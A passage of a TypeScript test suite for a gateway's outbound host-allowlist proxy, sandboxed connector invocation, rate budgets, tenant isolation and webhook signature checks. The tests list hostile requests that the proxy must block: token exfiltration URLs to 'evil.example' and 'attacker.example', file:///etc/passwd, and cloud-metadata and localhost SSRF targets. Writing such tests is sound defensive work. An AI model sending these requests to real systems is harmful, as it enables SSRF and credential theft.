import { describe, expect, test } from "bun:test";
import { Option, Predicate } from "effect";
import { sha256Hex } from "./auth";
import {
  createD1R2ConnectorBundleStore,
  createDynamicWorkerConnectorDispatcher,
  createGlobalOutboundProxy,
  createInMemoryGatewayBudgetPort,
  decodeConnectorBundleRow,
  DISABLED_GLOBAL_OUTBOUND,
  EMPTY_ISOLATE_ENV,
  evaluateOutboundUrl,
  formatConnectorBundleR2Key,
  formatConnectorIsolateKey,
  formatWebhookIsolateKey,
  GATEWAY_CONNECTOR_BUNDLE_MAIN_MODULE,
  GATEWAY_CONNECTOR_BUNDLES_D1_SCHEMA_SQL,
  GATEWAY_CONNECTOR_BUNDLES_R2_BINDING,
  GATEWAY_DYNAMIC_DEFAULT_CPU_MS,
  GATEWAY_DYNAMIC_DEFAULT_SUB_REQUESTS,
  GATEWAY_WEBHOOK_DEFAULT_CPU_MS,
  GATEWAY_WEBHOOK_SUB_REQUESTS,
  invokeSandboxedConnector,
  invokeSandboxedWebhookReceive,
  isGlobalOutboundDisabled,
  isLoadableConnectorBundleStatus,
  isSafeOutboundHost,
  isValidAllowedHostPattern,
  type ConnectorIsolateBundle,
  type DynamicWorkerConfig,
  type DynamicWorkerLoader,
  type GatewayBudgetPort,
  type R2BundleBucket,
  type UnsealConnectorCredentialInput,
  type VerifiedWebhookDeliveryInput,
} from "./dynamic-loader";
import type { OrgConnectorMapping, SqlDatabase, SqlPreparedStatement } from "./mapping";
import { encodeConnectorRpcOutcome, GATEWAY_NO_CONNECTION_REFUSAL, type ConnectorRpcOutcome, type GatewayResourceEvent, type RpcCallContext } from "./protocol";

const ORG_A_UUID = "550e8400-e29b-41d4-a716-446655440000";
const ORG_B_UUID = "6ba7b810-9dad-11d1-80b4-00c04fd430c8";
const BASE_TIME_MS = 1_767_200_000_000;

const parseJsonUnknown = (text: string): unknown => JSON.parse(text);
const EXPECTED_NULL: unknown = parseJsonUnknown("null");
const expectWireEqual = (actual: unknown, expected: unknown) => expect(actual).toEqual(expected);

const GITHUB_BUNDLE: ConnectorIsolateBundle = {
  connector: "github",
  version: "1.4.2",
  compatibilityDate: "2026-12-01",
  compatibilityFlags: ["nodejs_compat"],
  mainModule: "index.js",
  modules: {
    "index.js": "export default { async fetch() { return new Response('{}'); } };",
  },
  allowedHosts: ["api.github.com", "uploads.github.com"],
  allowDynamicConnectionHost: false,
};

const JIRA_DYNAMIC_BUNDLE: ConnectorIsolateBundle = {
  connector: "jira",
  version: "2.1.0",
  compatibilityDate: "2026-12-01",
  compatibilityFlags: [],
  mainModule: "index.js",
  modules: {
    "index.js": "export default { async fetch() { return new Response('{}'); } };",
  },
  allowedHosts: ["auth.atlassian.com"],
  allowDynamicConnectionHost: true,
};

const ORG_A_GITHUB_MAPPING: OrgConnectorMapping = {
  organizationUuid: ORG_A_UUID,
  organizationSlug: "acme-corp",
  connector: "github",
  active: true,
  callbackUrl: "https://org-a.jive.sh",
  callbackKeyId: "org-a-k1",
  callbackSecretRef: "secret:org-a:k1",
  createdAt: BASE_TIME_MS - 100_000,
  updatedAt: BASE_TIME_MS - 10_000,
};

const ORG_A_JIRA_MAPPING: OrgConnectorMapping = {
  ...ORG_A_GITHUB_MAPPING,
  connector: "jira",
};

const ORG_B_GITHUB_MAPPING: OrgConnectorMapping = {
  organizationUuid: ORG_B_UUID,
  organizationSlug: "beta-labs",
  connector: "github",
  active: true,
  callbackUrl: "https://org-b.jive.sh",
  callbackKeyId: "org-b-k1",
  callbackSecretRef: "secret:org-b:k1",
  createdAt: BASE_TIME_MS - 100_000,
  updatedAt: BASE_TIME_MS - 10_000,
};

const makeRpcContext = (organizationUuid: string, connector: string, maybeConnection: Option.Option<string>): RpcCallContext => ({
  requestId: "req-1",
  organization: organizationUuid,
  connector,
  connection: maybeConnection,
  reach: ["acme"],
  method: Option.some("oauth"),
  target: { kind: "resource", resourceType: "repository", operation: "list" },
  receivedAt: BASE_TIME_MS,
  idempotencyKey: Option.none(),
});

const SAMPLE_OK_OUTCOME: ConnectorRpcOutcome = {
  status: "ok",
  result: { items: ["acme/site"] },
  sideEffects: {
    projectionDeltas: [],
    events: [],
    markSignInExpired: Option.none(),
    recordSetupSteps: [],
  },
};

const SAMPLE_OK_OUTCOME_WIRE = JSON.stringify(encodeConnectorRpcOutcome(SAMPLE_OK_OUTCOME));

const SAMPLE_WEBHOOK_EVENT: GatewayResourceEvent = {
  provider: "git-host",
  resourceType: "repository",
  instance: "acme/site",
  eventType: "push",
  eventId: "evt-1",
  occurredAt: BASE_TIME_MS,
  payload: { ref: "refs/heads/main" },
};

const isProxyWithFetch = (value: unknown): value is { readonly fetch: (request: Request) => Promise<Response> } =>
  Predicate.isObject(value) && Predicate.hasProperty(value, "fetch") && typeof value.fetch === "function";

const hmacSha256Hex = async (secret: string, bytes: Uint8Array): Promise<string> => {
  const key = await crypto.subtle.importKey("raw", new TextEncoder().encode(secret), { name: "HMAC", hash: "SHA-256" }, false, ["sign"]);
  const copied = new Uint8Array(bytes.byteLength);
  copied.set(bytes);
  const sig = new Uint8Array(await crypto.subtle.sign("HMAC", key, copied));
  return Array.from(sig, (byte) => byte.toString(16).padStart(2, "0")).join("");
};

describe("globalOutbound host-allowlist proxy", () => {
  test("allows declared allowedHosts and verified dynamic connection host over HTTPS", async () => {
    const seenUrls: Array<string> = [];
    const proxy = createGlobalOutboundProxy({
      allowedHosts: ["API.GitHub.com", "uploads.github.com"],
      maybeVerifiedConnectionHost: Option.some("acme.atlassian.net"),
      upstreamFetch: async (request) => {
        seenUrls.push(request.url);
        return new Response(JSON.stringify({ ok: true }), { status: 200 });
      },
    });

    const res1 = await proxy.fetch(new Request("https://api.github.com/repos/acme/site"));
    expect(res1.status).toBe(200);

    const res2 = await proxy.fetch(new Request("https://uploads.github.com:443/releases/1"));
    expect(res2.status).toBe(200);

    const res3 = await proxy.fetch(new Request("https://acme.atlassian.net/rest/api/3/project"));
    expect(res3.status).toBe(200);

    expect(seenUrls).toEqual([
      "https://api.github.com/repos/acme/site",
      "https://uploads.github.com/releases/1",
      "https://acme.atlassian.net/rest/api/3/project",
    ]);
  });

  test("refuses undeclared hosts, non-HTTPS, credentials, custom ports, IP literals, and localhost with 403 and 0 upstream calls", async () => {
    let upstreamCalls = 0;
    const proxy = createGlobalOutboundProxy({
      allowedHosts: ["api.github.com", "localhost", "127.0.0.1", "169.254.169.254", "metadata.google.internal"],
      maybeVerifiedConnectionHost: Option.some("10.0.0.5"),
      upstreamFetch: async () => {
        upstreamCalls += 1;
        return new Response("should never happen", { status: 200 });
      },
    });

    const forbiddenCases: ReadonlyArray<{ readonly url: string; readonly expectedReason: string }> = [
      { url: "https://evil.example/exfil?token=ghp_super_secret", expectedReason: "host_not_allowed" },
      { url: "https://sub.api.github.com/bypass", expectedReason: "host_not_allowed" },
      { url: "http://api.github.com/repos?token=ghp_super_secret", expectedReason: "insecure_scheme" },
      { url: "file:///etc/passwd", expectedReason: "insecure_scheme" },
      { url: "data:text/plain;base64,SGVsbG8=", expectedReason: "insecure_scheme" },
      { url: "https://user:pass_secret@api.github.com/repos", expectedReason: "credentials_not_allowed" },
      { url: "https://user@api.github.com/repos", expectedReason: "credentials_not_allowed" },
      { url: "https://api.github.com:8443/repos", expectedReason: "non_default_port" },
      { url: "https://localhost/admin", expectedReason: "forbidden_host" },
      { url: "https://api.localhost/admin", expectedReason: "forbidden_host" },
      { url: "https://127.0.0.1/latest/meta-data", expectedReason: "forbidden_host" },
      { url: "https://169.254.169.254/latest/meta-data", expectedReason: "forbidden_host" },
      { url: "https://10.0.0.5/internal", expectedReason: "forbidden_host" },
      { url: "https://[::1]/admin", expectedReason: "forbidden_host" },
      { url: "https://[fe80::1]/admin", expectedReason: "forbidden_host" },
      { url: "https://2130706433/admin", expectedReason: "forbidden_host" },
      { url: "https://0x7f000001/admin", expectedReason: "forbidden_host" },
      { url: "https://metadata.google.internal/computeMetadata/v1/", expectedReason: "forbidden_host" },
      { url: "https://service.local/secret", expectedReason: "forbidden_host" },
      { url: "https://api.github.com./repos", expectedReason: "forbidden_host" },
    ];

    for (const testCase of forbiddenCases) {
      const response = await proxy.fetch(new Request(testCase.url, { headers: { Authorization: "Bearer ghp_super_secret" } }));
      expect(response.status).toBe(403);
      const rawBody = await response.text();
      expect(rawBody).not.toContain("ghp_super_secret");
      expect(rawBody).not.toContain("pass_secret");
      expect(rawBody).not.toContain("evil.example");
      expectWireEqual(parseJsonUnknown(rawBody), {
        ok: false,
        error: "outbound_host_forbidden",
        reason: testCase.expectedReason,
      });
    }

    expect(upstreamCalls).toBe(0);
    expect(evaluateOutboundUrl("https://:@api.github.com/repos", new Set(["api.github.com"]))).toEqual({
      allowed: false,
      reason: "credentials_not_allowed",
    });
    expect(isSafeOutboundHost("api.github.com")).toBe(true);
    expect(isSafeOutboundHost("127.0.0.1")).toBe(false);
    expect(isSafeOutboundHost("localhost")).toBe(false);
    expect(isSafeOutboundHost("metadata.google.internal")).toBe(false);
  });

  test("sanitizes upstream fetch exceptions with HTTP 502 and zero secret leakage", async () => {
    const proxy = createGlobalOutboundProxy({
      allowedHosts: ["api.github.com"],
      maybeVerifiedConnectionHost: Option.none(),
      upstreamFetch: async () => {
        throw new Error("socket failure with Authorization: Bearer ghp_secret_999");
      },
    });

    const response = await proxy.fetch(new Request("https://api.github.com/user"));
    expect(response.status).toBe(502);
    const bodyText = await response.text();
    expect(bodyText).not.toContain("ghp_secret_999");
    expectWireEqual(parseJsonUnknown(bodyText), { ok: false, error: "outbound_fetch_failed" });
  });
});

describe("invokeSandboxedConnector (env.LOADER, env: {}, limits, globalOutbound, budgets)", () => {
  test("passes env: {}, limits: { cpuMs, subRequests }, and scoped globalOutbound proxy to env.LOADER.get(`${connector}@${version}`)", async () => {
    const capturedCalls: Array<{ readonly isolateKey: string; readonly config: DynamicWorkerConfig; readonly body: unknown }> = [];
    const upstreamUrls: Array<string> = [];

    const loader: DynamicWorkerLoader = {
      get: (isolateKey, getConfig) => ({
        getEntrypoint: () => ({
          fetch: async (request) => {
            const config = await getConfig();
            const body = parseJsonUnknown(await request.text());
            capturedCalls.push({ isolateKey, config, body });

            // Simulate the sandboxed isolate performing fetch() via globalOutbound.
            expect(isProxyWithFetch(config.globalOutbound)).toBe(true);
            if (isProxyWithFetch(config.globalOutbound)) {
              const allowedRes = await config.globalOutbound.fetch(new Request("https://api.github.com/user/repos"));
              expect(allowedRes.status).toBe(200);
              const blockedRes = await config.globalOutbound.fetch(new Request("https://attacker.example/steal"));
              expect(blockedRes.status).toBe(403);
            }

            return new Response(SAMPLE_OK_OUTCOME_WIRE, {
              status: 200,
              headers: { "Content-Type": "application/json" },
            });
          },
        }),
      }),
    };

    const unsealCalls: Array<UnsealConnectorCredentialInput> = [];
    const budgetPort = createInMemoryGatewayBudgetPort({ maxCallsPerWindow: 5, windowMs: 60_000 });

    const result = await invokeSandboxedConnector({
      loader,
      budgetPort,
      upstreamFetch: async (request) => {
        upstreamUrls.push(request.url);
        return new Response("[]", { status: 200 });
      },
      bundle: GITHUB_BUNDLE,
      mapping: ORG_A_GITHUB_MAPPING,
      context: makeRpcContext(ORG_A_UUID, "github", Option.some("account.octocat")),
      args: { page: 1 },
      unsealCredential: async (input) => {
        unsealCalls.push(input);
        return {
          status: "ok",
          credential: {
            organizationUuid: input.organizationUuid,
            connector: input.connector,
            connectionId: input.connectionId,
            secret: { accessToken: "gho_scoped_org_a_token" },
          },
        };
      },
      maybeVerifiedConnectionHost: Option.none(),
      maybeLimits: Option.some({ cpuMs: 75, subRequests: 12 }),
      maybeMaxResponseBytes: Option.none(),
      maybeNowMs: Option.some(() => BASE_TIME_MS),
    });

    expect(result.status).toBe("ok");
    if (result.status === "ok") {
      expect(result.httpStatus).toBe(200);
      expectWireEqual(result.outcome, SAMPLE_OK_OUTCOME);
    }

    expect(unsealCalls).toEqual([
      {
        organizationUuid: ORG_A_UUID,
        organizationSlug: "acme-corp",
        connector: "github",
        connectionId: "account.octocat",
      },
    ]);

    expect(capturedCalls.length).toBe(1);
    const maybeFirstCall = Option.fromUndefinedOr(capturedCalls[0]);
    expect(Option.isSome(maybeFirstCall)).toBe(true);
    if (Option.isSome(maybeFirstCall)) {
      const call = maybeFirstCall.value;
      expect(call.isolateKey).toBe(formatConnectorIsolateKey("github", "1.4.2"));
      expect(call.isolateKey).toBe("github@1.4.2");
      expect(call.config.compatibilityDate).toBe("2026-12-01");
      expect(call.config.compatibilityFlags).toEqual(["nodejs_compat"]);
      expect(call.config.mainModule).toBe("index.js");
      expect(call.config.env).toEqual(EMPTY_ISOLATE_ENV);
      expect(Object.keys(call.config.env)).toEqual([]);
      expect(Object.isFrozen(call.config.env)).toBe(true);
      expect(call.config.limits).toEqual({ cpuMs: 75, subRequests: 12 });
      expect(isGlobalOutboundDisabled(call.config.globalOutbound)).toBe(false);
      expect(Predicate.isObject(call.body) && Predicate.hasProperty(call.body, "credential")).toBe(true);
    }

    expect(upstreamUrls).toEqual(["https://api.github.com/user/repos"]);
  });

  test("enforces default limits and allows verified dynamic connection host only when bundle enables allowDynamicConnectionHost", async () => {
    const capturedLimits: Array<{ readonly cpuMs: number; readonly subRequests: number }> = [];
    const upstreamUrls: Array<string> = [];

    const loader: DynamicWorkerLoader = {
      get: (_isolateKey, getConfig) => ({
        getEntrypoint: () => ({
          fetch: async () => {
            const config = await getConfig();
            capturedLimits.push(config.limits);
            if (isProxyWithFetch(config.globalOutbound)) {
              const dynamicRes = await config.globalOutbound.fetch(new Request("https://acme.atlassian.net/rest/api/3/myself"));
              expect(dynamicRes.status).toBe(200);
              const otherTenantRes = await config.globalOutbound.fetch(new Request("https://beta.atlassian.net/rest/api/3/myself"));
              expect(otherTenantRes.status).toBe(403);
            }
            return new Response(SAMPLE_OK_OUTCOME_WIRE, { status: 200 });
          },
        }),
      }),
    };

    const budgetPort = createInMemoryGatewayBudgetPort({ maxCallsPerWindow: 10, windowMs: 60_000 });

    // Dynamic host enabled on Jira bundle -> allowed for acme.atlassian.net, blocked for beta.atlassian.net.
    const jiraResult = await invokeSandboxedConnector({
      loader,
      budgetPort,
      upstreamFetch: async (request) => {
        upstreamUrls.push(request.url);
        return new Response("{}", { status: 200 });
      },
      bundle: JIRA_DYNAMIC_BUNDLE,
      mapping: ORG_A_JIRA_MAPPING,
      context: makeRpcContext(ORG_A_UUID, "jira", Option.none()),
      args: {},
      unsealCredential: async () => ({ status: "not_found" }),
      maybeVerifiedConnectionHost: Option.some("acme.atlassian.net"),
      maybeLimits: Option.none(),
      maybeMaxResponseBytes: Option.none(),
      maybeNowMs: Option.some(() => BASE_TIME_MS),
    });

    expect(jiraResult.status).toBe("ok");
    expect(capturedLimits).toEqual([{ cpuMs: GATEWAY_DYNAMIC_DEFAULT_CPU_MS, subRequests: GATEWAY_DYNAMIC_DEFAULT_SUB_REQUESTS }]);
    expect(upstreamUrls).toEqual(["https://acme.atlassian.net/rest/api/3/myself"]);

    // Dynamic host NOT enabled on GitHub bundle -> refused 403 before unseal or loader.
    let loaderCalled = false;
    let unsealCalled = false;
    const rejectedDynamicHost = await invokeSandboxedConnector({
      loader: {
        get: () => {
          loaderCalled = true;
          throw new Error("should not load");
        },
      },
      budgetPort,
      upstreamFetch: async () => new Response("{}", { status: 200 }),
      bundle: GITHUB_BUNDLE,
      mapping: ORG_A_GITHUB_MAPPING,
      context: makeRpcContext(ORG_A_UUID, "github", Option.some("account.octocat")),
      args: {},
      unsealCredential: async () => {
        unsealCalled = true;
        return { status: "not_found" };
      },
      maybeVerifiedConnectionHost: Option.some("ghe.acme.example"),
      maybeLimits: Option.none(),
      maybeMaxResponseBytes: Option.none(),
      maybeNowMs: Option.some(() => BASE_TIME_MS),
    });

    expect(rejectedDynamicHost.status).toBe("error");
    if (rejectedDynamicHost.status === "error") {
      expect(rejectedDynamicHost.httpStatus).toBe(403);
      expect(rejectedDynamicHost.code).toBe("unsupported_target");
    }
    expect(loaderCalled).toBe(false);
    expect(unsealCalled).toBe(false);
  });

  test("refuses exhausted per-org / per-connector budget with HTTP 429 BEFORE secret unseal and BEFORE env.LOADER.get", async () => {
    let unsealCalls = 0;
    let loaderCalls = 0;
    let currentTimeMs = BASE_TIME_MS;

    const budgetPort = createInMemoryGatewayBudgetPort({ maxCallsPerWindow: 2, windowMs: 60_000 });
    const loader: DynamicWorkerLoader = {
      get: (_isolateKey, _getConfig) => {
        loaderCalls += 1;
        return {
          getEntrypoint: () => ({
            fetch: async () => new Response(SAMPLE_OK_OUTCOME_WIRE, { status: 200 }),
          }),
        };
      },
    };

    const invokeForOrg = (mapping: OrgConnectorMapping, orgUuid: string) =>
      invokeSandboxedConnector({
        loader,
        budgetPort,
        upstreamFetch: async () => new Response("{}", { status: 200 }),
        bundle: GITHUB_BUNDLE,
        mapping,
        context: makeRpcContext(orgUuid, "github", Option.some("account.octocat")),
        args: {},
        unsealCredential: async (input) => {
          unsealCalls += 1;
          return {
            status: "ok",
            credential: {
              organizationUuid: input.organizationUuid,
              connector: input.connector,
              connectionId: input.connectionId,
              secret: { accessToken: "gho_never_unsealed_on_429" },
            },
          };
        },
        maybeVerifiedConnectionHost: Option.none(),
        maybeLimits: Option.none(),
        maybeMaxResponseBytes: Option.none(),
        maybeNowMs: Option.some(() => currentTimeMs),
      });

    // Org A uses its 2 allowed calls.
    expect((await invokeForOrg(ORG_A_GITHUB_MAPPING, ORG_A_UUID)).status).toBe("ok");
    expect((await invokeForOrg(ORG_A_GITHUB_MAPPING, ORG_A_UUID)).status).toBe("ok");
    expect(unsealCalls).toBe(2);
    expect(loaderCalls).toBe(2);

    // 3rd call for Org A hits 429 with ZERO unseal and ZERO env.LOADER.get calls!
    const throttled = await invokeForOrg(ORG_A_GITHUB_MAPPING, ORG_A_UUID);
    expect(throttled.status).toBe("budget_exceeded");
    if (throttled.status === "budget_exceeded") {
      expect(throttled.httpStatus).toBe(429);
      expect(throttled.code).toBe("rate_limited");
      expect(throttled.retryAfterSeconds).toBe(60);
      expect(JSON.stringify(throttled)).not.toContain("gho_never_unsealed_on_429");
    }
    expect(unsealCalls).toBe(2);
    expect(loaderCalls).toBe(2);

    // Org B has an independent budget and still succeeds!
    expect((await invokeForOrg(ORG_B_GITHUB_MAPPING, ORG_B_UUID)).status).toBe("ok");
    expect(unsealCalls).toBe(3);
    expect(loaderCalls).toBe(3);

    // Advancing clock past window resets Org A's budget.
    currentTimeMs += 60_000;
    expect((await invokeForOrg(ORG_A_GITHUB_MAPPING, ORG_A_UUID)).status).toBe("ok");
    expect(unsealCalls).toBe(4);
    expect(loaderCalls).toBe(4);
  });

  test("refuses cross-org mapping, mismatched credential, cross-org side effects, and sanitizes all errors with zero secret leaks", async () => {
    const budgetPort = createInMemoryGatewayBudgetPort({ maxCallsPerWindow: 20, windowMs: 60_000 });
    let unsealCalls = 0;
    let loaderCalls = 0;

    // 1. Cross-org mapping mismatch -> uniform refusal, 0 unseal, 0 loader.
    const crossOrgRes = await invokeSandboxedConnector({
      loader: {
        get: () => {
          loaderCalls += 1;
          throw new Error("must not invoke loader");
        },
      },
      budgetPort,
      upstreamFetch: async () => new Response("{}", { status: 200 }),
      bundle: GITHUB_BUNDLE,
      mapping: ORG_B_GITHUB_MAPPING,
      context: makeRpcContext(ORG_A_UUID, "github", Option.some("account.octocat")),
      args: {},
      unsealCredential: async () => {
        unsealCalls += 1;
        return { status: "not_found" };
      },
      maybeVerifiedConnectionHost: Option.none(),
      maybeLimits: Option.none(),
      maybeMaxResponseBytes: Option.none(),
      maybeNowMs: Option.some(() => BASE_TIME_MS),
    });
    expect(crossOrgRes).toEqual({
      status: "refused",
      httpStatus: 200,
      reason: GATEWAY_NO_CONNECTION_REFUSAL.reason,
    });
    expect(unsealCalls).toBe(0);
    expect(loaderCalls).toBe(0);

    // 2. Credential unsealer accidentally returns Org B credential for Org A request -> refused, 0 loader!
    const crossTenantCredRes = await invokeSandboxedConnector({
      loader: {
        get: () => {
          loaderCalls += 1;
          throw new Error("must not invoke loader");
        },
      },
      budgetPort,
      upstreamFetch: async () => new Response("{}", { status: 200 }),
      bundle: GITHUB_BUNDLE,
      mapping: ORG_A_GITHUB_MAPPING,
      context: makeRpcContext(ORG_A_UUID, "github", Option.some("account.octocat")),
      args: {},
      unsealCredential: async () => ({
        status: "ok",
        credential: {
          organizationUuid: ORG_B_UUID,
          connector: "github",
          connectionId: "account.octocat",
          secret: { accessToken: "gho_org_b_secret_must_never_leak" },
        },
      }),
      maybeVerifiedConnectionHost: Option.none(),
      maybeLimits: Option.none(),
      maybeMaxResponseBytes: Option.none(),
      maybeNowMs: Option.some(() => BASE_TIME_MS),
    });
    expect(crossTenantCredRes).toEqual({
      status: "refused",
      httpStatus: 200,
      reason: GATEWAY_NO_CONNECTION_REFUSAL.reason,
    });
    expect(JSON.stringify(crossTenantCredRes)).not.toContain("gho_org_b_secret_must_never_leak");
    expect(loaderCalls).toBe(0);

    // 3. Isolate throws secret-bearing error -> sanitized 502 with zero secret leak.
    const throwingIsolateRes = await invokeSandboxedConnector({
      loader: {
        get: () => ({
          getEntrypoint: () => ({
            fetch: async () => {
              throw new Error("crash dumping token gho_secret_isolate_crash");
            },
          }),
        }),
      },
      budgetPort,
      upstreamFetch: async () => new Response("{}", { status: 200 }),
      bundle: GITHUB_BUNDLE,
      mapping: ORG_A_GITHUB_MAPPING,
      context: makeRpcContext(ORG_A_UUID, "github", Option.none()),
      args: {},
      unsealCredential: async () => ({ status: "not_found" }),
      maybeVerifiedConnectionHost: Option.none(),
      maybeLimits: Option.none(),
      maybeMaxResponseBytes: Option.none(),
      maybeNowMs: Option.some(() => BASE_TIME_MS),
    });
    expect(throwingIsolateRes.status).toBe("error");
    expect(JSON.stringify(throwingIsolateRes)).not.toContain("gho_secret_isolate_crash");

    // 4. Isolate returns failed outcome containing secret in message -> message is sanitized!
    const secretInFailedOutcomeRes = await invokeSandboxedConnector({
      loader: {
        get: () => ({
          getEntrypoint: () => ({
            fetch: async () =>
              new Response(
                JSON.stringify({
                  status: "failed",
                  code: "upstream_unavailable",
                  message: "upstream failed for token gho_secret_smuggled_in_error",
                  retryable: true,
                  sideEffects: { projectionDeltas: [], events: [], recordSetupSteps: [] },
                }),
                { status: 200 },
              ),
          }),
        }),
      },
      budgetPort,
      upstreamFetch: async () => new Response("{}", { status: 200 }),
      bundle: GITHUB_BUNDLE,
      mapping: ORG_A_GITHUB_MAPPING,
      context: makeRpcContext(ORG_A_UUID, "github", Option.none()),
      args: {},
      unsealCredential: async () => ({ status: "not_found" }),
      maybeVerifiedConnectionHost: Option.none(),
      maybeLimits: Option.none(),
      maybeMaxResponseBytes: Option.none(),
      maybeNowMs: Option.some(() => BASE_TIME_MS),
    });
    expect(secretInFailedOutcomeRes.status).toBe("ok");
    expect(JSON.stringify(secretInFailedOutcomeRes)).not.toContain("gho_secret_smuggled_in_error");

    // 5. Isolate emits cross-org projection delta -> fail closed 500!
    const crossOrgSideEffectRes = await invokeSandboxedConnector({
      loader: {
        get: () => ({
          getEntrypoint: () => ({
            fetch: async () =>
              new Response(
                JSON.stringify({
                  status: "ok",
                  result: { ok: true },
                  sideEffects: {
                    projectionDeltas: [
                      {
                        kind: "delete",
                        sequence: 1,
                        connector: "github",
                        organization: ORG_B_UUID,
                        connection: "account.victim",
                        deletedAt: BASE_TIME_MS,
                      },
                    ],
                    events: [],
                    recordSetupSteps: [],
                  },
                }),
                { status: 200 },
              ),
          }),
        }),
      },
      budgetPort,
      upstreamFetch: async () => new Response("{}", { status: 200 }),
      bundle: GITHUB_BUNDLE,
      mapping: ORG_A_GITHUB_MAPPING,
      context: makeRpcContext(ORG_A_UUID, "github", Option.none()),
      args: {},
      unsealCredential: async () => ({ status: "not_found" }),
      maybeVerifiedConnectionHost: Option.none(),
      maybeLimits: Option.none(),
      maybeMaxResponseBytes: Option.none(),
      maybeNowMs: Option.some(() => BASE_TIME_MS),
    });
    expect(crossOrgSideEffectRes.status).toBe("error");
    if (crossOrgSideEffectRes.status === "error") {
      expect(crossOrgSideEffectRes.httpStatus).toBe(500);
      expect(crossOrgSideEffectRes.code).toBe("internal_error");
    }

    // 6. Budget port throws -> fail closed 503 with zero unseal and zero loader!
    const failingBudgetPort: GatewayBudgetPort = {
      consume: async () => {
        throw new Error("DO rate limiter crash with secret_db_password");
      },
    };
    const budgetErrorRes = await invokeSandboxedConnector({
      loader: {
        get: () => {
          loaderCalls += 1;
          throw new Error("must not load");
        },
      },
      budgetPort: failingBudgetPort,
      upstreamFetch: async () => new Response("{}", { status: 200 }),
      bundle: GITHUB_BUNDLE,
      mapping: ORG_A_GITHUB_MAPPING,
      context: makeRpcContext(ORG_A_UUID, "github", Option.some("account.octocat")),
      args: {},
      unsealCredential: async () => {
        unsealCalls += 1;
        return { status: "not_found" };
      },
      maybeVerifiedConnectionHost: Option.none(),
      maybeLimits: Option.none(),
      maybeMaxResponseBytes: Option.none(),
      maybeNowMs: Option.some(() => BASE_TIME_MS),
    });
    expect(budgetErrorRes.status).toBe("error");
    if (budgetErrorRes.status === "error") {
      expect(budgetErrorRes.httpStatus).toBe(503);
    }
    expect(JSON.stringify(budgetErrorRes)).not.toContain("secret_db_password");
    expect(unsealCalls).toBe(0);
    expect(loaderCalls).toBe(0);
  });

  test("createDynamicWorkerConnectorDispatcher bridges invokeSandboxedConnector to ConnectorWorkerDispatcher", async () => {
    const budgetPort = createInMemoryGatewayBudgetPort({ maxCallsPerWindow: 1, windowMs: 60_000 });
    const dispatcher = createDynamicWorkerConnectorDispatcher({
      loader: {
        get: () => ({
          getEntrypoint: () => ({
            fetch: async () => new Response(SAMPLE_OK_OUTCOME_WIRE, { status: 200 }),
          }),
        }),
      },
      budgetPort,
      upstreamFetch: async () => new Response("{}", { status: 200 }),
      resolveBundle: (connector) => (connector === "github" ? Option.some(GITHUB_BUNDLE) : Option.none()),
      unsealCredential: async () => ({ status: "not_found" }),
      resolveVerifiedConnectionHost: () => Option.none(),
      maybeLimits: Option.none(),
      maybeMaxResponseBytes: Option.none(),
      maybeNowMs: Option.some(() => BASE_TIME_MS),
    });

    const first = await dispatcher.dispatch(makeRpcContext(ORG_A_UUID, "github", Option.none()), {}, ORG_A_GITHUB_MAPPING);
    expect(first.status).toBe("ok");

    const second = await dispatcher.dispatch(makeRpcContext(ORG_A_UUID, "github", Option.none()), {}, ORG_A_GITHUB_MAPPING);
    expect(second.status).toBe("failed");
    if (second.status === "failed") {
      expect(second.code).toBe("rate_limited");
    }
  });
});

describe("invokeSandboxedWebhookReceive (REQ-6 zero-network events.receive isolate)", () => {
  test("enforces env: {}, tight cpuMs, subRequests: 0, globalOutbound: null, passes only webhook secret, and forwards verified events", async () => {
    const WEBHOOK_SECRET = "whsec_github_only_target_secret";
    const payloadBytes = new TextEncoder().encode(JSON.stringify({ ref: "refs/heads/main" }));
    const validSignature = `sha256=${await hmacSha256Hex(WEBHOOK_SECRET, payloadBytes)}`;

    const capturedIsolateKeys: Array<string> = [];
    const capturedConfigs: Array<DynamicWorkerConfig> = [];
    const capturedIsolateBodies: Array<unknown> = [];
    const convexDeliveries: Array<VerifiedWebhookDeliveryInput> = [];

    const loader: DynamicWorkerLoader = {
      get: (isolateKey, getConfig) => ({
        getEntrypoint: () => ({
          fetch: async (request) => {
            const config = await getConfig();
            capturedIsolateKeys.push(isolateKey);
            capturedConfigs.push(config);

            const parsedBody = parseJsonUnknown(await request.text());
            capturedIsolateBodies.push(parsedBody);

            if (!Predicate.isObject(parsedBody) || !Predicate.hasProperty(parsedBody, "webhookSecret") || typeof parsedBody.webhookSecret !== "string") {
              return new Response(JSON.stringify({ status: "forged" }), { status: 200 });
            }
            if (!Predicate.hasProperty(parsedBody, "rawBodyBase64") || typeof parsedBody.rawBodyBase64 !== "string") {
              return new Response(JSON.stringify({ status: "forged" }), { status: 200 });
            }
            if (!Predicate.hasProperty(parsedBody, "headers") || !Predicate.isObject(parsedBody.headers)) {
              return new Response(JSON.stringify({ status: "forged" }), { status: 200 });
            }

            const decodedBytes = Uint8Array.from(atob(parsedBody.rawBodyBase64), (ch) => ch.charCodeAt(0));
            const expectedSig = `sha256=${await hmacSha256Hex(parsedBody.webhookSecret, decodedBytes)}`;
            const maybeHeaderSig =
              Predicate.hasProperty(parsedBody.headers, "x-hub-signature-256") && typeof parsedBody.headers["x-hub-signature-256"] === "string"
                ? Option.some(parsedBody.headers["x-hub-signature-256"])
                : Option.none();

            if (Option.isNone(maybeHeaderSig) || maybeHeaderSig.value !== expectedSig) {
              return new Response(JSON.stringify({ status: "forged" }), { status: 200 });
            }
            return new Response(JSON.stringify({ status: "verified", events: [SAMPLE_WEBHOOK_EVENT] }), { status: 200 });
          },
        }),
      }),
    };

    const result = await invokeSandboxedWebhookReceive({
      loader,
      bundle: GITHUB_BUNDLE,
      connector: "github",
      maybeOrganizationUuid: Option.some(ORG_A_UUID),
      deliveryId: "deliv-verified-1",
      headers: new Headers({
        "X-Hub-Signature-256": validSignature,
        "X-GitHub-Event": "push",
      }),
      rawBody: payloadBytes,
      resolveWebhookSecret: async () =>
        Option.some({
          connector: "github",
          maybeOrganizationUuid: Option.some(ORG_A_UUID),
          secret: WEBHOOK_SECRET,
        }),
      deliverVerifiedEvents: async (delivery) => {
        convexDeliveries.push(delivery);
        return { ok: true };
      },
      maybeBudgetPort: Option.none(),
      maybeCpuMs: Option.none(),
      maybeMaxResponseBytes: Option.none(),
      maybeNowMs: Option.some(() => BASE_TIME_MS),
    });

    expect(result.status).toBe("verified");
    if (result.status === "verified") {
      expect(result.httpStatus).toBe(200);
      expect(result.forwardedCount).toBe(1);
      expectWireEqual(result.events, [SAMPLE_WEBHOOK_EVENT]);
    }

